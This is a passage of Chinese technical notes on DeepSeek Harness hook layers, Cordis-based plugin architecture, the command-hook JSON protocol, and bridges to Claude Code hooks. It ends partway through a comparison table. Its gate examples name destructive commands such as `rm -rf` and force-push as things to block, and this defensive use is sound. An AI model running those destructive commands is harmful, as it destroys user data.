# DeepSeek Harness（DSH）钩子机制、Cordis 中间人、插件契约与受控部署素材

> 日期：2026-12-31。性质：11-AI工程 项目原始材料，收录关于 DeepSeek Harness（DSH）钩子体系、Cordis 中间人原理、与 Claude Code 的对比、插件开发契约、不可绕过管控方案与 profile 概念的连续技术问答；只作取证来源，不作现行结论。
>
> 来源：2026-12-31 08:19—11:29 与阿布的连续对话，共 16 轮提问（其中多轮为「太专业了 / 没看明白」的通俗化重讲与方案落地追问）；随后按落地需要对 `dsh-locked/` 部署包的文件清单、片段代码与远程托管脚本做了完整展开。
>
> 补遗说明：2026-12-31 11:29 的第 16 轮问答「白名单和黑名单应该是什么样子的」作为第十五章补遗收入，不改写前十四章的当时对话记录；第十一章 11.3 的 `policy.json` 保留原貌，第十五章记录其后续加固。
>
> 整理说明：按主题分章，忠实保留答复中的一句话结论、类比、结构化对比表、代码示例与 Mermaid 图；对话中以内联 SVG 呈现的两张图形，此处转写为等价 Mermaid 图，节点与语义与原图一致。口径集中声明如下：第八章的「三道锁」与第九章的 `dsh-locked/` 部署包属基于对话推演与公开文档查证提出的工程方案，**未在本机实测运行**，其中策略插件的 `ctx.tools.guard()` 调用为语义示意、函数签名以所部署 DSH 版本源码为准；第十章 profile 部分先专业口径后「点套餐」通俗口径，后者是应「不太明白」反馈所做的降维重讲，二者内容一致。上述补充均不与对话原文混同，未增补对话之外的实体结论。
>
> 边界与关系：本件聚焦 DSH 作为 Agent 运行时的扩展与管控机制，与 `00-原始材料/03-私域AI-Agent-Harness部署安全边界材料.md`（私域部署下 Harness 隔离与接口授权的逐问评估）互为补充——03 是部署域边界评估，本件是 DSH 内部扩展点与强制策略的工程素材；与 `00-原始材料/06-AI运行机制与作业指南严格执行机制研究素材.md` 同属 Agent 运行机理脉络，06 讲上下文装配与严格执行机制，本件讲具体运行时 DSH 的钩子与插件化实现。本件不替代 `01-研究报告/` 下的报告，不作本项目结论依据。本项目记忆独立，本件不写入 AOS 根记忆。
>
> 取证基准：公开文档检索日期 2026-12-31，DSH npm 当前版本 `0.4.0-rc.2`；文档基线见「来源与取证口径」。

---

## 目录

- 第一章 总纲：DSH 的钩子是什么，分哪三层
  - 1.1 一句话结论 · 1.2 三层体系全景 · 1.3 概念分层对照
- 第二章 原生拦截点：DSH 自带的可挂钩位置
  - 2.1 派发模式五种 · 2.2 可拦截事件目录（15 个） · 2.3 只观察事件目录 · 2.4 工具执行五段流水线 · 2.5 双事件平面与易混边界
- 第三章 官方兼容桥与社区 hooks 插件
  - 3.1 官方 Claude / Codex 桥：钩子映射表 · 3.2 桥协议要点 · 3.3 社区 CC 风格插件对比 · 3.4 命令钩子 stdin/stdout 协议 · 3.5 选型与版本边界
- 第四章 钩子通俗化：每个钩子的时机、常见用途与注意
  - 4.1 全貌表 · 4.2 十一个钩子逐个详解 · 4.3 两类划分 · 4.4 两个走查例子 · 4.5 规则小抄
- 第五章 钩子的原理与运行机制
  - 5.1 底层模型：事件总线 + 可逆插队 · 5.2 四种排队方式 · 5.3 洋葱链的三种走法 · 5.4 一次工具调用从头到尾 · 5.5 外部命令钩子的翻译层 · 5.6 三个易错认知
- 第六章 Cordis 中间人：内核薄、一切皆插件
  - 6.1 一句话结论 · 6.2 内核薄在哪 · 6.3 Context 内部三样东西 · 6.4 空间维度：响应式依赖 · 6.5 时间维度：可逆回滚 · 6.6 作用域分层 · 6.7 一次请求中的串联 · 6.8 对钩子的意义与代价
- 第七章 大白话重讲：墙上的插座
  - 7.1 焊电线 vs 插座 · 7.2 插座与广播 · 7.3 术语—大白话对照表
- 第八章 与 Claude Code 的对比
  - 8.1 核心差异表 · 8.2 三个相同场景的两边做法 · 8.3 为什么「中间人」只在 DSH 被强调 · 8.4 生态与现状差异
- 第九章 插件开发契约
  - 9.1 插头规格 · 9.2 用电申报 · 9.3 广播规矩 · 9.4 拔插头规矩 · 9.5 配置契约 · 9.6 能力契约 · 9.7 装载契约 · 9.8 最小插件示例 · 9.9 四个常见坑
- 第十章 不可绕过管控：禁止 / 只允许，且用户无法更改
  - 10.1 前提判断：常规做法为何都不够 · 10.2 三道锁总览 · 10.3 锁 1：配置面只读 · 10.4 锁 2：进程外隔离 · 10.5 锁 3：单调守卫 · 10.6 可选锁 4：外部审计 · 10.7 需求落点表 · 10.8 诚实边界
- 第十一章 具体可操作部署包 `dsh-locked/`
  - 11.1 文件清单 · 11.2 策略与守卫代码 · 11.3 容器与网络配置 · 11.4 本地部署操作步骤 · 11.5 验收清单 · 11.6 规则调整方式
- 第十二章 防篡改落位：把部署包放到用户碰不到的地方
  - 12.1 一句话结论 · 12.2 路径 B（推荐）：远端托管 · 12.3 服务端初始化脚本 · 12.4 受控文件交换 · 12.5 路径 A（同机 Windows）：缓解而非根治 · 12.6 本轮对部署包的改动
- 第十三章 profile 是什么
  - 13.1 专业口径：接线图 · 13.2 目录结构与五层叠加 · 13.3 常见说法辨析 · 13.4 实操命令 · 13.5 大白话口径：点套餐 · 13.6 用户确认
- 第十四章 关键术语速查
- 第十五章 补遗：工具与命令黑白名单（2026-12-31 11:29 后续问答）
  - 15.1 一句话结论 · 15.2 黑白名单对照 · 15.3 白名单形态 · 15.4 黑名单形态 · 15.5 判定顺序与绕过风险 · 15.6 三层名单对齐与加固记录
- Mermaid 图索引（9 张）
- 来源与取证口径

---

## 第一章 总纲：DSH 的钩子是什么，分哪三层

### 1.1 一句话结论

**DSH 内核并不提供一份固定的 `hooks.json` 事件清单，它提供的是 Cordis 类型化拦截点（事件瀑布）；平时说的「DSH 钩子」通常指三层——原生拦截点、官方 Claude/Codex 兼容桥、社区 CC 风格 hooks 插件。**

通俗版：**DSH 把「干活」拆成一连串有名字的节点，每个节点对外喊一声；钩子就是你提前登记的一个回应函数，轮到你时决定「放行、拦下、改一下，或者只记一笔」。**

### 1.2 三层体系全景

```mermaid
flowchart TB
    subgraph L3["第三层 · 社区 CC 风格插件（shell 命令钩子）"]
        C1["dsh-hooks-plugin · 8 事件"]
        C2["@will2zhaoyc/dsh-hooks · 12 事件"]
        C3["dsh-plugin-hooks · 2 事件"]
    end
    subgraph L2["第二层 · 官方兼容桥（迁移旧 hooks.json）"]
        B1["dsh-hooks-claude-code"]
        B2["dsh-hooks-codex"]
        B3["dsh-hook-protocol · 共享库"]
    end
    subgraph L1["第一层 · DSH 原生拦截点（Cordis 事件瀑布）"]
        A1["tools/pre-execute · 门禁"]
        A2["tools/execute · 环绕"]
        A3["tools/post-execute · 改写"]
        A4["agent/pre-step · 装配前"]
        A5["approval/request · 审批"]
        A6["约 50 个 emit 通知事件"]
    end
    C1 & C2 & C3 --> L2
    B1 & B2 --> L1
    B3 -. "共享 wire 协议" .-> B1 & B2
```

### 1.3 概念分层对照

| 层次 | 是什么 | 何时用 | 返回值形态 |
|---|---|---|---|
| 原生拦截点 | 挂在 Cordis 事件上的普通插件 | 新写扩展（官方推荐） | 类型化对象，无序列化边界 |
| 官方兼容桥 | 把 CC / Codex `hooks.json` 翻译到同一拦截点 | 迁移已有 shell 钩子配置 | 子进程 stdin/stdout JSON + 退出码 |
| 社区 hooks 插件 | 完整的 CC 风格 shell 钩子引擎 | 要 CC 风格事件全集、控制台、审计 | 命令 stdout JSON 决策 |

> 官方明确：native 插件**能更强大地做到桥做的一切**，桥只作为兼容路径存在；凡是新写的东西，都应该做 native 插件。

---

## 第二章 原生拦截点：DSH 自带的可挂钩位置

### 2.1 派发模式五种

通过 `ctx.on(event, handler)` 挂载，发布侧用 `ctx.emit()` / `ctx.parallel()` / `ctx.waterfall()`。

| 模式 | 语义 | 典型 |
|---|---|---|
| `emit` | 同步触发，不等监听器 | `agent/error` |
| `parallel` | 异步并行，`await` 全部 | `session/flush` |
| `serial` | 串行依次执行 | `agent/turn-stopping` |
| `bail` | 首个 bail 即停 | 事件类型定义中存在该模式 |
| `waterfall` | 监听器连成 `next()` 链 | `tools/pre-execute`、`agent/request` |

**铁律：waterfall 必须调 `next()`，漏调会短路整条链。**

### 2.2 可拦截事件目录（15 个，waterfall / serial）

| 域 | 事件 | 模式 | 用途 |
|---|---|---|---|
| 工具 | `tools/pre-execute` | waterfall | 执行前门禁，返回 `allow / deny / ask` |
| 工具 | `tools/execute` | waterfall | around 包装：超时、重试、指标（只可替换 `signal`） |
| 工具 | `tools/post-execute` | waterfall | 结果 accept / block / replace content / 追加 `additionalContexts` |
| 工具 | `tools/ptc-dispatch-log` | waterfall | PTC 子调用分发日志 |
| Agent | `agent/pre-step` | waterfall | 每步装配前：压缩、上下文注入、提示词拦截 |
| Agent | `agent/request` | waterfall | 模型请求装配替换 |
| Agent | `agent/request-error` | waterfall | 请求失败恢复（重试、上下文溢出压缩） |
| Agent | `agent/turn-stopping` | serial | 阻止本轮结束（阻塞即强推下一步） |
| 审批 | `approval/request` | waterfall | 人工审批闸门 |
| 提问 | `user-questions/request` | waterfall | 用户问答闸门 |
| 文件 | `fs/write-intent`、`fs/edit-intent` | waterfall | 写/编辑前意图检查（先读后编辑等） |
| 提示词 | `system-prompt/assemble` | waterfall | 系统提示词片段装配 |
| 模型流 | `llm/stream` | waterfall | 流式输出处理 |
| 遥测 | `session-telemetry/record` | waterfall | 遥测记录改写 |

### 2.3 只观察事件目录（节选）

`agent/created` / `disposed` / `error` / `status` / `session-start` / `assistant-stream`、`agent/inbox/inserted` / `claimed` / `discarded`、`session/created` / `disposed` / `event` / `flush`(parallel)、`tools/result` / `change`、`subagent/start` / `end` / `provider-added` / `provider-removed`、`fs/observed`、`goal/changed`、`llm/adapters-updated`、`settings/updated` / `document-updated`、`skills/change`、`credentials/reference-updated`、`commands/change`、`authorization/settled`、`workflow/*`、`api-session/*`、`cordis/*` 等。某版本事件矩阵统计为 67 个 harness-owned 事件（emit 50 / waterfall 14 / serial 1 / parallel 1）。

### 2.4 工具执行五段流水线

```mermaid
flowchart LR
    A["tool/call 记账"] --> B["tools/pre-execute 瀑布<br/>门禁/沙箱/权限/钩子"]
    B --> C["单调守卫 ctx.tools.guard<br/>deny 后不可翻回 allow"]
    C --> D["ctx.approval 一次性审批<br/>缺席或无法应答即 deny"]
    D --> E["tools/execute 环绕<br/>超时/重试/指标"]
    E --> F["工具体 execute"]
    F --> G["projectContent 准备内容"]
    G --> H["tools/post-execute 瀑布<br/>接受/阻止/替换/补上下文"]
    H --> I["finalizeContent + 快照冻结"]
    I --> J["tools/result 通知 + tool/result 持久日志"]
```

要点：工具本体**不 import 任何策略服务**；门禁、审批、守卫、超时、结果改写全部挂在链上，跨工具系列复用；MCP 并入的工具也走同一条流水线（名字规范化为 `mcp__<server>__<raw>`）。单调守卫顺序即安全语义，不可重排。

### 2.5 双事件平面与易混边界

| 平面 | 载体 | 语义 | 例子 |
|---|---|---|---|
| Cordis 进程内事件 | 内存，`ctx.on` / `ctx.emit` | 瞬时通知、hook 链，随插件卸载注销 | `agent/status`、`tools/pre-execute` |
| SessionEvent 会话日志 | append-only，默认 zstd 压缩 | 事件溯源、可恢复事实，重启不丢 | `user/message`、`tool/call`、`tool/result` |

> **易混点**：`tools/result`（复数，进程内通知）≠ `tool/result`（单数，持久化会话事件）。要观察持久日志需监听 `session/event` 再判 `event.type`；自定义持久事件须先 augment `SessionEventMap`，否则 `session.append` 拒绝未知类型。

---

## 第三章 官方兼容桥与社区 hooks 插件

### 3.1 官方 Claude / Codex 桥：钩子映射表

三个包：`dsh-hook-protocol`（共享 shell-hook wire 协议，不是插件）、`@deepseek-ai/dsh-hooks-claude-code`、`@deepseek-ai/dsh-hooks-codex`。

| Claude Code 钩子 | DSH 拦截点 | 映射能力 |
|---|---|---|
| `SessionStart` | `agent/session-start` (emit) | `additionalContext` → `agent.inject()` 进新会话 |
| `UserPromptSubmit` | `agent/pre-step` (waterfall) | `deny` → reject；仅上下文 → `next()` 后附加 |
| `PreToolUse` | `tools/pre-execute` (waterfall) | `deny` → deny；`ask` → ask |
| `PostToolUse` | `tools/post-execute` (waterfall) | `deny` → block + feedback |
| `Stop` | `agent/turn-stopping` (serial) | 阻塞的 Stop 经 `steer()` 强推下一步 |
| `SubagentStart` | `subagent/start` (emit) | `additionalContext` → 注入活的子 agent |
| `SubagentStop` | `subagent/end` (emit) | 只观察 |

Codex 桥实现 10 个点里的 5 个（`PreToolUse` / `PostToolUse` / `SessionStart` / `UserPromptSubmit` / `Stop`），用 `block`(exit 2) 代替 `deny`，`PreToolUse` 无 `allow`/`ask`。

### 3.2 桥协议要点

- **exit code 2 = 阻塞**（带 stderr）；其他失败是非阻塞错误。
- **合并取最严格**：`deny > ask > allow`；`continue:false` 首现即粘住；`additionalContext` / `systemMessages` 按序累积。
- **matcher**：`claude` 模式纯 `[A-Za-z0-9_|]+` 当字面量（管道 = 精确交替），其余当正则；`codex` 模式恒为无锚正则。
- **`hook/*` 事件**为 log-only，配对 `hook/invoked` 与 `hook/result`，stderr 摘要截到 `stderrSummaryMaxChars`。
- 仅 `type: 'command'` 会执行；`http` / `mcp_tool` / `prompt` / `agent` 解析后跳过并告警。
- 配置只在装载时解析**一次**，`configPath` 是**进程级**（相对路径按启动 cwd 解析，不按 session 发现）；读取/解析失败隔离（记日志、注册零钩子）。
- 验证命令：`dsh web --dump-config | grep -iE "hook"`；`zstdcat ~/.dsh/sessions/*/*/session*.jsonl.zstd | grep -E '"hook/' | head`。

### 3.3 社区 CC 风格插件对比

| 插件 | 提供的事件 | 特点 |
|---|---|---|
| `dsh-hooks-plugin` (0.2.15) | `PreToolUse`、`PostToolUse`、`PostToolUseFailure`、`UserPromptSubmit`、`SessionStart`、`SessionEnd`、`Stop`、`SubagentEnd` | 四层配置（全局→预设→项目→local）、热重载、子代理默认触发、`command`+`http`、CC 去重键对齐 |
| `@will2zhaoyc/dsh-hooks` (0.5.0) | 上述之外还有 `PermissionRequest`、`Notification`、`SubagentStart`、`PreCompact`，共 **12 个** | 原生引擎、SSE 事件流、可选 JSONL 审计、内容替换、四类 `Notification`；支持 DSH >=0.3.0-rc.4 <0.4.0 |
| `dsh-plugin-hooks` | `pre-tool`、`post-tool` | 极简，JSON 配置 + `/hooks`、`/hooks-reload` |

### 3.4 命令钩子 stdin/stdout 协议

stdin 单行 JSON：

```json
{
  "hook_event_name": "PreToolUse",
  "session_id": "...",
  "cwd": "/path/to/project",
  "tool_name": "bash",
  "tool_input": { "command": "brew install node" },
  "tool_use_id": "...",
  "dsh_profile": "desktop"
}
```

stdout JSON 决策：

```json
{
  "hookSpecificOutput": {
    "hookEventName": "PreToolUse",
    "permissionDecision": "deny",
    "permissionDecisionReason": "blocked",
    "additionalContext": "..."
  }
}
```

字段：`type`（`command` / `http`；`prompt`/`agent` v1 不做）、`matcher`、`if`（权限规则语法如 `Bash(git *)`、`Read(*.ts)`）、`timeout`（秒，默认 60）、`shell`、`once`、`async`、`asyncRewake`、`statusMessage`、`onFailure`（`continue` 默认 / `block`）。`PostToolUse` 与 `PostToolUseFailure` 支持 DSH 扩展 `hookSpecificOutput.content` 替换结果内容。

环境变量：`DSH_HOOK_EVENT`、`DSH_HOOK_ID`、`DSH_SESSION_ID`、`CLAUDE_PROJECT_DIR` 等（桥支持 CC 变量替换，社区插件有的不注入 CC 专属变量）。

### 3.5 选型与版本边界

新写扩展 → native 插件；迁移旧 `hooks.json` → 官方桥；要完整 CC 钩子体验（审批、通知、子代理）→ `@will2zhaoyc/dsh-hooks`，但注意其 0.5.0 兼容区间与 0.4.0 rc 存在版本错配。命令钩子经 `ctx.shell` 执行并继承沙箱策略——**hook 是用户策略，不是沙箱，按宿主权限运行，必须当作可信代码**。

---

## 第四章 钩子通俗化：每个钩子的时机、常见用途与注意

> 应「太专业了」反馈所做的降维重讲，保留原名作对照但不以术语为主角。

### 4.1 全貌表

| 阶段 | 钩子 | 一句话 |
|---|---|---|
| 开场 | 开工时 / 你发话后 | 塞背景、定规矩 |
| 干活 | 动手前 / 动手后 / 动手失败后 | 门禁 + 自动化 |
| 交互 | 要审批时 / 收尾前 | 替你拍板、逼它别偷懒 |
| 旁支 | 派小弟前后 / 压缩前 / 结束时 / 通知 | 记录与提醒为主 |

### 4.2 十一个钩子逐个详解

**1. 开工时（`SessionStart`）**
- 时机：新对话刚建立、Agent 刚被创建，模型还没收到第一条用户消息。
- 用途：注入项目约定（「用 pnpm、提交前跑测试」）、设环境变量或激活工具链、告诉模型当前工作区有哪些目录。
- 注意：只能加东西，**拦不住会话创建**；每次新会话都跑，别在里面干重活。

**2. 你发话后（`UserPromptSubmit`）**
- 时机：用户按下回车、这句话已进会话，但模型还没开始这一轮推理。
- 用途：每轮动态补上下文（当前 git 分支、时间、待办）、预处理用户输入、按关键词阻断某些请求。
- 注意：既能补话也能直接打回输入；纯文本输出会作为附加上下文送给模型。

**3. 动手前（`PreToolUse`）← 用得最多**
- 时机：模型已决定调某工具、参数已定好，但工具还没执行；`matcher` 按工具名，`if` 可按参数细筛。
- 用途：安全门禁（拦 `rm -rf`、拦生产目录、拦 force-push）、只读模式、敏感文件转人工确认、审计「模型想干什么」。
- 注意：**只能放行 / 拒绝 / 要求确认，不能改写工具参数**；拒绝后模型收到 `Error: <理由>`，理由要写清楚以便自我纠偏。

**4. 动手后（`PostToolUse`）**
- 时机：工具成功跑完、结果已生成，还没送回给模型。
- 用途：改完文件自动跑 lint / 格式化 / 类型检查、截断或脱敏超长输出、追加提示、替换结果内容、记录耗时。
- 注意：追加提示和替换内容是两回事——前者保留原结果，后者顶掉原结果；多条规则依次执行。

**5. 动手失败后（`PostToolUseFailure`）**
- 时机：工具报错、超时或被中断，`isError: true` 结果出来时。
- 用途：补排错建议、把堆栈转成模型易读短提示、失败计数告警、防模型反复撞同一堵墙。
- 注意：只有单独配了才触发；未配时 `PostToolUse` 照常覆盖失败场景。

**6. 要审批时（`PermissionRequest`）**
- 时机：DSH 正要弹窗问用户「允许吗」那一刻。
- 用途：无人值守场景自动拍板——只读命令放行一次、某类危险操作直接拒绝，减少弹窗打断。
- 注意：放行是**仅此一次**（`allowed-once`），非永久授权；不给明确决策或脚本异常就落回 UI 弹窗；不支持改参数。

**7. 快要收尾时（`Stop`）**
- 时机：模型觉得这轮活干完了、准备停下来交还控制权时。
- 用途：强制收尾条件——「先跑测试再结束」「检查未提交改动」「结束前给变更摘要」，拦下来逼它再走一步。
- 注意：最容易写成死循环，脚本里要用 `stop_hook_active` 之类标记防重复拦自己；脚本超时或出错在这里不产生阻断效果。

**8. 派小弟前后（`SubagentStart` / `SubagentEnd`）**
- 时机：主 Agent 委派子任务出去 / 子任务回来那一刻；载荷带 `agent_id`、`agent_type`、`delegation_depth`。
- 用途：给子任务注入额外边界、统计委派次数与耗时、追踪多 Agent 协作链路、记录所用模型/提供方。
- 注意：**只能旁观，拦不住委派**；子任务默认继承工具钩子，不能把「小弟」当绕门禁的后门。

**9. 压缩历史前（`PreCompact`）**
- 时机：聊天太长、系统准备把早期对话压成摘要前；能区分自动/手动触发（`manual`/`auto`）。
- 用途：记录压缩时间与次数、观察 token 压力、把待保留要点写进日志。
- 注意：DSH 没有压缩前拦截点，只能看一眼，**拦不住压缩本身**。

**10. 结束时（`SessionEnd`）**
- 时机：会话关闭、销毁时。
- 用途：清理临时文件、写会话归档或工时、把临时审计数据落盘。
- 注意：只旁观；配置生命周期跟随所在目录。

**11. 需要你注意时（`Notification`）**
- 时机：系统想提醒用户，四类来源——`permission_prompt`（审批）、`question`（提问）、`idle_prompt`（发呆超时，可配延迟秒数）、`error`（出错）。
- 用途：转发审批/报错到外部通知渠道、记录「模型卡住等我多久」、可观测性。
- 注意：只旁观，改不了提醒本身；matcher 匹配四类类型名。

### 4.3 两类划分

| 类型 | 能否改变流程 | 举例 |
|---|---|---|
| 能插手 | 能拦、能改、能补话 | 动手前、动手后、你发话后、收尾前、要审批时 |
| 只旁观 | 只看一眼、记一笔 | 开工/收工、子任务起止、压缩前、通知 |

DSH 原生可插手位置归为四块：**工具执行前后**、**模型请求发出前后**、**审批与提问**、**文件读写之前**；社区插件的事件名是兼容 Claude Code 起的别名，背后挂的就是这几个位置。

### 4.4 两个走查例子

- 「每次改完代码自动跑一遍检查」→ 挂**动手后**，匹配写/改文件，命令填 `npm run lint`。
- 「不许碰生产目录」→ 挂**动手前**，匹配跑命令，脚本发现路径不对就返回「拒绝」，操作直接不执行，模型看到拒绝理由。

### 4.5 规则小抄

退出码 `0` = 放行；`2` = 拦住并把错误输出当理由；其他非零默认放行（除非设「出错即拦」）；多条规则冲突取最严格「**拒绝 > 询问 > 放行**」；`once` = 一次会话只跑一次，`async` = 后台跑不参与拦截。

---

## 第五章 钩子的原理与运行机制

### 5.1 底层模型：事件总线 + 可逆插队

DSH 内核很薄，所有能力都是插件。插件之间不互相直接调用，而是通过 Cordis 上下文发布/监听事件。两个性质：

- **可逆**：插件卸载时，它挂的所有监听按后进先出自动拆掉，不留残留；
- **两套账本**：内存里的即时事件（跑完就散，用于拦截/联动）vs 会话日志（只追加、压缩存盘，用于恢复/回放）。钩子挂的是前者。

### 5.2 四种排队方式

| 排队方式 | 人话 | 能不能拦 | 典型位置 |
|---|---|---|---|
| 广播 | 喊一嗓子，不等回应 | 不能 | 会话创建、出错、子任务起止 |
| 并行 | 同时通知所有人，等全部回来 | 不能 | 会话落盘 |
| 排队 | 一个处理完轮下一个 | 部分能 | 收尾前 |
| 洋葱链（waterfall） | 过安检，每人拿「放行给下一位」的 `next()` | **能** | 动手前、动手后、请求发出前、审批 |

### 5.3 洋葱链的三种走法

1. **放行**：检查完调 `next()`；
2. **拦下**：不调 `next()`，直接返回拒绝 → **短路**，后面所有钩子都不跑；
3. **回头加工**：先调 `next()` 让后面跑完，等结果回来再改一下、补一句 → 「洋葱」名字的由来（进去一层、出来一层）。

### 5.4 一次工具调用从头到尾

| 步骤 | 发生什么 | 谁能插手 |
|---|---|---|
| 1 | 模型说「我要调 X」，先把调用记进日志 | 只记账，还没执行 |
| 2 | 过**动手前**洋葱链 | 权限、沙箱、自定义规则：放行/拒绝/要求确认 |
| 3 | 过**不可翻案的守卫** | 同步检查；一旦拒绝，后面不能改成允许 |
| 4 | 过**审批** | 需要确认就弹窗；无人应答 → **一律拒绝**（fail-closed） |
| 5 | 真正执行工具 | 外面裹超时、重试、指标；取消协作式（给信号不硬杀） |
| 6 | 整理结果呈现内容 | 定义方先准备好内容 |
| 7 | 过**动手后**洋葱链 | 接受、拦截、替换结果、追加上下文 |
| 8 | 规范化并**冻结**最终结果，落权威日志，通知 UI | 到此定稿，不再改写 |
| 9 | 追加的提醒按先来后到作为补充消息发给模型 | 保证可回放 |

设计收益：策略有统一落点，工具本体不耦合策略服务；加一条规则不用改任何工具代码。

### 5.5 外部命令钩子的翻译层

```mermaid
flowchart LR
    A["事件触发"] --> B["matcher 找命中规则"]
    B --> C["起子进程跑命令"]
    C --> D["事件打成一行 JSON<br/>从 stdin 喂入"]
    D --> E["读 stdout JSON + 退出码"]
    E --> F["翻译成原生决策<br/>回到洋葱链"]
```

约定：`0` 放行、`2` 拦住（stderr 作理由）、其他非零默认只记错；`matcher` 管工具/事件、`if` 管参数，命中命令并行跑、决策按配置顺序合并；经 `ctx.shell` 继承工作目录、沙箱策略与超时。

### 5.6 三个易错认知

1. **不是所有钩子都能拦**——取决于挂在哪个节点（广播只能看）。
2. **钩子 ≠ 沙箱**——钩子是用户策略，以宿主权限运行；真正隔离靠沙箱/容器。
3. **能拦的通常改不了参数**——动手前不能改 `tool_input`；想改输出只能在动手后替换结果内容。

---

## 第六章 Cordis 中间人：内核薄、一切皆插件

### 6.1 一句话结论

**中间人（Cordis Context）把「插件直接认识彼此」换成「插件只认两本公开目录——我要什么服务、我听什么事件」，并额外记一本「反做账」，让任何接入都能在运行时干净地换掉或撤回。**

### 6.2 内核薄在哪

内核只干三件事：**加载/卸载插件、维护中间人、按配置把服务接起来**。它不知道怎么改文件、怎么调模型、怎么跑 bash。

| | 传统框架 | DSH |
|---|---|---|
| 能力在哪 | 核心写死（循环、工具、模型调用） | 全是平起平坐的插件 |
| 想改行为 | 找预留扩展点；没留就 fork 源码 | 挂插件或改一行配置 |
| 扩展点 | 提前挖好的几个洞 | **整个内核本身都是插槽** |

### 6.3 Context 内部三样东西

```mermaid
flowchart TB
    subgraph P["插件层（彼此不直接连线）"]
        P1["能力提供方<br/>shell / 模型"]
        P2["能力使用方<br/>bash 工具"]
        P3["钩子插件<br/>监听与拦截"]
    end
    subgraph CTX["Cordis 上下文（中间人）"]
        S["服务插槽<br/>ctx.shell · ctx.llm · ctx.tools"]
        E["事件总线<br/>tools/pre-execute · agent/pre-step"]
        R["可逆账本<br/>每条副作用配 dispose"]
    end
    P1 --> S
    P2 --> S
    P2 --> E
    P3 --> E
    P1 --> R
    P2 --> R
    P3 --> R
```

| 部件 | 人话 | 解决的约定 |
|---|---|---|
| 服务注册表 | 墙上一排带名字的插座 | 「我要找谁干活」 |
| 事件总线 | 楼里的广播 + 拦截链 | 「干活前后谁要插一脚」 |
| 可逆账本 | 每个插件的「反做清单」 | 「装上了怎么干净地撤」 |

`ctx.llm`、`ctx.tools`、`ctx.shell`、`ctx.sessions`、`ctx.agentLoop`、`ctx.subagents` 不是全局变量，是**插槽**。一个完整能力由三角色组成（seam）：**插座定义 + 提供方 + 使用方**；只写实现不算加了能力。

### 6.4 空间维度：依赖是「响应式」的

```mermaid
flowchart LR
    A["换掉 ctx.shell 提供方<br/>本地 → 远程沙箱"] --> B["依赖方自动停用再激活<br/>Bash · PTY · LSP"]
    B --> C["使用方代码<br/>一行不改，整体搬家"]
```

普通依赖注入只在启动时查一次；Cordis 的依赖是活的（Coeffect）：提供方出现 → 依赖方自动激活；消失 → 自动停用；被替换 → 先停用再接新提供方激活。所以换 `ctx.shell` 提供方时 Bash/PTY/LSP 一起搬进沙箱。

### 6.5 时间维度：副作用是「可逆」的

```mermaid
flowchart LR
    A["卸载插件<br/>触发登记过的反做清单"] --> B["LIFO 逆序回滚<br/>监听 → 服务 → 资源"]
    B --> C["状态复原<br/>不留悬空引用"]
```

每个 `apply(ctx)` 做的注册服务、挂监听、起进程、写环境变量，都被记成一笔可撤销操作，卸载时后进先出逆序回滚（先拆监听、再撤服务、最后释放资源，避免上层悬空）。这解释了热装热卸不漏内存、装 hooks 插件连已存活会话都能补接线、卸载后环境变量被恢复。

> 出处：Cordis 源自 Koishi 框架（作者 Shigma），设计内核为「时空可组合性」——空间上可替换、时间上可撤销，都收敛到 Context 一个类型。

### 6.6 作用域分层

可从父 Context 派生子 Context（如 `agent.ctx`）：子级继承父级服务与工具，可**遮蔽**同名服务/工具（仅该 agent 可见）；`restrict` 可对继承工具加 allow/deny 掩码，多个掩码取交集、祖先掩码穿透嵌套；子级自己注册的工具对掩码豁免（委派子 agent 时其回报工具仍存活）。

**边界**：这是实时可见性组合，**不是安全边界**；真正隔离靠沙箱。

### 6.7 一次请求中的串联

| 时刻 | Context 在做什么 |
|---|---|
| 启动 | 读 `cordis.yml` / profile / patch → 按依赖顺序激活插件：提供方登记、消费方注入、钩子挂事件 |
| 用户发话 | `agent/pre-step` 瀑布流经压缩、提示词装配、计划模式、钩子桥等 |
| 模型调工具 | `tools/pre-execute` → 守卫 → 审批 → `tools/execute` → 工具体经 `ctx.shell` 执行 → `tools/post-execute` → 冻结结果 |
| 运行中热换 | 新提供方登记 → 依赖方自动停用再激活；旧插件 dispose 逆序回滚 |
| 会话落盘 | 与 append-only 会话事件流配合，遥测/投影/恢复共用一份日志 |

### 6.8 对钩子的意义与代价

钩子不是特殊 API，只是「往事件总线上登记了一个 handler」：官方安全门禁、Claude/Codex 兼容桥、社区 hooks 插件地位平等；多个钩子叠在同一 `waterfall` 上按 `next()` 串联、按「拒绝 > 询问 > 放行」合并；热装热卸靠时间维度；换本地/沙箱/远程执行靠空间维度。

**代价**：所有协作走公开约定（服务契约、事件名、派发模式），`agent-loop` 与事件目录是全系统公共契约——真要改循环必须同步更新架构文档；私自 `import` 具体提供方会破坏可替换性。

---

## 第七章 大白话重讲：墙上的插座

> 应「没看明白呢」反馈，放弃架构术语，用单一画面重讲第六章。

### 7.1 焊电线 vs 插座

- **没中间人 = 焊死**：`bash` 工具要执行命令，直接 `import` 本地 shell 的实现；`PTY`、`LSP` 也焊过去。想换成远程沙箱，三根线全剪了挨个重焊；漏剪一根，它就还在本地偷偷跑。
- **有中间人 = 墙上的插座**：墙里埋一排标准插座，每个有名字（`shell`、`llm`、`tools`）。「本地 shell」把插头插进 `shell` 插座；`bash`/`PTY`/`LSP` 只从 `shell` 插座取电，**压根不知道插的是本地机器还是沙箱**。换沙箱 = 拔旧插头插新插头，三个工具一个字不改。卸载插件 = 拔插头，墙上不留断线头、不短路。
- **广播喇叭**：楼里谁要动手了就喊一嗓子「要调工具了」，谁关心就搭一句「等等，这条不让跑」，喊话的人不认识搭话的人，也没存对方电话——这就是「事件」。

### 7.2 一句话定调

**中间人 = 一面装好插座的墙 + 一个广播喇叭；插件只认插座名和广播内容，不认彼此的脸。**

### 7.3 术语—大白话对照表

| 前面那些词 | 其实就是 |
|---|---|
| 服务插槽 `ctx.shell` | 墙上有名字的插座 |
| 提供方 / 使用方 | 插插头的 / 取电的 |
| 事件总线 | 楼里的广播喇叭 |
| 钩子 | 听到广播搭一句话的人 |
| 可逆回滚 | 拔插头，不留断线头 |
| 「不互相直接调用」 | 谁都不认谁的脸，只认插座名和广播内容 |

---

## 第八章 与 Claude Code 的对比

### 8.1 核心差异表

**一句结论**：Claude Code 是「做好的成品，外面开了很多插孔」；DSH 是「一套造产品的积木，连产品本身都是拼出来的」。

| | Claude Code（CC） | DeepSeek Harness（DSH） |
|---|---|---|
| 是什么 | 完整的 Agent 应用 | 造 Agent 的运行时底座 |
